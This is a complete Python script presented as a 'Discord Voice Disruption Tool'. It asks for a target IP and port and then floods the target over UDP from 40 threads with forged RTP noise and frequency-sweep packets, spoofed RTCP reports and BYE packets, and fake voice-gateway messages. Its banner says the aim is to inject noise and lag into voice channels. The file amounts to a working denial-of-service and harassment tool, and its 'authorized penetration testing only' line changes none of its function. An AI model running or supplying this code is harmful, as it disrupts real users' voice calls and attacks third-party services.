#!/usr/bin/env python3
"""
Discord Voice Disruption Tool - Interactive Mode
Target IP and Port are entered at runtime.
For authorized penetration testing only.
"""

import socket
import struct
import random
import threading
import time
import os
import sys
import json

# === CONFIGURATION ===
VOICE_THREADS = 30
NOISE_THREADS = 10
PACKET_BURST = 50

# Global target
TARGET_IP = ""
TARGET_PORT = 0

# ============================================================
# PACKET GENERATORS (Same as before)
# ============================================================

def generate_noise_packet(volume=255):
    version = 2
    padding = 0
    extension = 1
    cc = 0
    marker = 1
    payload_type = 120
    
    seq = random.randint(0, 65535)
    ts = random.randint(0, 0xFFFFFFFF)
    ssrc = random.randint(0, 0xFFFFFFFF)
    
    rtp = struct.pack('!BBHII',
        (version << 6) | (padding << 5) | (extension << 4) | cc,
        (marker << 7) | payload_type,
        seq, ts, ssrc
    )
    
    ext_hdr = struct.pack('!HH', 0xBEDE, 0x0001)
    ext_data = struct.pack('!HH', 0x1090, 0xFFFF)
    
    toc = bytes([0xFC])
    noise_len = random.choice([120, 240, 360, 480])
    noise_data = bytes([volume] * noise_len)
    
    total = len(rtp) + len(ext_hdr) + len(ext_data) + len(toc) + len(noise_data)
    padding_needed = max(0, 200 - total)
    padding_data = bytes([0x00] * padding_needed)
    
    packet = rtp + ext_hdr + ext_data + toc + noise_data + padding_data
    
    if random.random() < 0.3:
        packet = packet[:2] + bytes([random.randint(100, 127)]) + packet[3:]
    
    return packet


def generate_frequency_sweep_packet():
    base = generate_noise_packet(volume=200)
    freq_data = bytearray()
    for i in range(200):
        if (i // 4) % 2 == 0:
            freq_data.append(0xFF)
        else:
            freq_data.append(0x00)
    
    modified = bytearray(base)
    for i in range(min(len(freq_data), len(modified) - 40)):
        if 40 + i < len(modified):
            modified[40 + i] = freq_data[i]
    
    return bytes(modified)


def generate_rtcp_feedback():
    version = 2
    padding = 0
    rc = 0
    pt = 200
    length = 6
    
    ssrc = random.randint(0, 0xFFFFFFFF)
    ntp_msw = int(time.time()) + 2208988800
    ntp_lsw = random.randint(0, 0xFFFFFFFF)
    rtp_ts = random.randint(0, 0xFFFFFFFF)
    pkt_count = random.randint(0, 0xFFFFFFFF)
    octet_count = random.randint(0, 0xFFFFFFFF)
    
    header = struct.pack('!BBH',
        (version << 6) | (padding << 5) | rc,
        pt, length
    )
    
    body = struct.pack('!IIIHHI',
        ssrc, ntp_msw, ntp_lsw,
        rtp_ts & 0xFFFF,
        (rtp_ts >> 16) & 0xFFFF,
        pkt_count
    )
    
    return header + body + struct.pack('!I', octet_count)


def generate_voice_gateway_packet():
    speaking_data = {
        "op": 1,
        "d": {
            "speaking": random.randint(0, 3),
            "delay": random.randint(0, 1000),
            "ssrc": random.randint(0, 0xFFFFFFFF)
        }
    }
    json_str = json.dumps(speaking_data).encode()
    header = bytes([0x80, 0x01])
    return header + json_str + b'\x00' * (100 - len(json_str) - len(header))


def generate_rtp_ssrc_flood():
    packet = generate_noise_packet()
    fake_ssrc = random.randint(0, 0xFFFFFFFF)
    packet = packet[:8] + struct.pack('!I', fake_ssrc) + packet[12:]
    return packet


def generate_disconnect_packets():
    version = 2
    padding = 0
    rc = 0
    pt = 203
    length = 1
    ssrc = random.randint(0, 0xFFFFFFFF)
    header = struct.pack('!BBH',
        (version << 6) | (padding << 5) | rc,
        pt, length
    )
    return header + struct.pack('!I', ssrc)


# ============================================================
# THREADS
# ============================================================

def voice_disruption_thread(thread_id, sock):
    last_report = time.time()
    sent = 0
    
    while True:
        try:
            for _ in range(PACKET_BURST):
                choice = random.random()
                
                if choice < 0.4:
                    packet = generate_noise_packet(volume=255)
                elif choice < 0.7:
                    packet = generate_frequency_sweep_packet()
                else:
                    packet = generate_rtcp_feedback()
                
                sock.sendto(packet, (TARGET_IP, TARGET_PORT))
                sent += 1
            
            time.sleep(random.uniform(0.001, 0.01))
            
            now = time.time()
            if now - last_report >= 3:
                rate = sent / (now - last_report)
                print(f"[Voice-{thread_id:02d}] Disrupting @ {rate:.0f} pps", flush=True)
                sent = 0
                last_report = now
                
        except Exception as e:
            time.sleep(0.5)


def latency_injection_thread(thread_id, sock):
    last_report = time.time()
    sent = 0
    
    while True:
        try:
            for _ in range(PACKET_BURST // 2):
                choice = random.random()
                
                if choice < 0.3:
                    packet = generate_voice_gateway_packet()
                elif choice < 0.6:
                    packet = generate_rtp_ssrc_flood()
                else:
                    packet = generate_disconnect_packets()
                
                sock.sendto(packet, (TARGET_IP, TARGET_PORT))
                sent += 1
            
            time.sleep(random.uniform(0.005, 0.02))
            
            now = time.time()
            if now - last_report >= 3:
                rate = sent / (now - last_report)
                print(f"[Ping-{thread_id:02d}] Latency injection @ {rate:.0f} pps", flush=True)
                sent = 0
                last_report = now
                
        except Exception as e:
            time.sleep(0.5)


# ============================================================
# MAIN - With Interactive Input
# ============================================================

def get_target():
    """Get target IP and port from user input."""
    global TARGET_IP, TARGET_PORT
    
    print("\n" + "="*60)
    print("  Discord Voice Disruption Tool - Interactive Mode")
    print("="*60)
    
    while True:
        ip = input("\n[?] Enter target IP address: ").strip()
        try:
            socket.inet_aton(ip)
            TARGET_IP = ip
            break
        except socket.error:
            print("[!] Invalid IP address. Try again.")
    
    while True:
        try:
            port = input("[?] Enter target port (default: 7011): ").strip()
            if port == "":
                TARGET_PORT = 7011
                break
            TARGET_PORT = int(port)
            if 1 <= TARGET_PORT <= 65535:
                break
            else:
                print("[!] Port must be between 1 and 65535")
        except ValueError:
            print("[!] Invalid port number")
    
    print(f"\n[+] Target set to: {TARGET_IP}:{TARGET_PORT}")


def main():
    get_target()
    
    print(f"""
╔═══════════════════════════════════════════════════════════════╗
║          Discord Voice Disruption & Latency Tool              ║
║             Authorized Penetration Testing Only               ║
╠═══════════════════════════════════════════════════════════════╣
║  Target: {TARGET_IP}:{TARGET_PORT}                               ║
║  Voice Disruption Threads: {VOICE_THREADS}                                ║
║  Latency Injection Threads: {NOISE_THREADS}                                ║
║  Effect: Noise/Screeching in audio + High Ping/Lag           ║
╚═══════════════════════════════════════════════════════════════╝
    """)
    
    # Create sockets
    socks = []
    for i in range(3):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            socks.append(s)
        except:
            pass
    
    if not socks:
        print("[!] Failed to create sockets")
        return
    
    print("[*] Launching voice disruption threads...")
    threads = []
    
    for i in range(VOICE_THREADS):
        sock = socks[i % len(socks)]
        t = threading.Thread(target=voice_disruption_thread, args=(i, sock), daemon=True)
        t.start()
        threads.append(t)
    
    print("[*] Launching latency injection threads...")
    for i in range(NOISE_THREADS):
        sock = socks[(i + 1) % len(socks)]
        t = threading.Thread(target=latency_injection_thread, args=(i, sock), daemon=True)
        t.start()
        threads.append(t)
    
    print(f"\n[+] All {len(threads)} threads running!")
    print("[+] Effects: Noise in voice channel + Increased ping")
    print("[+] Press Ctrl+C to stop.\n")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...")
    
    for s in socks:
        s.close()
    
    print("[+] Done.")


if __name__ == "__main__":
    main()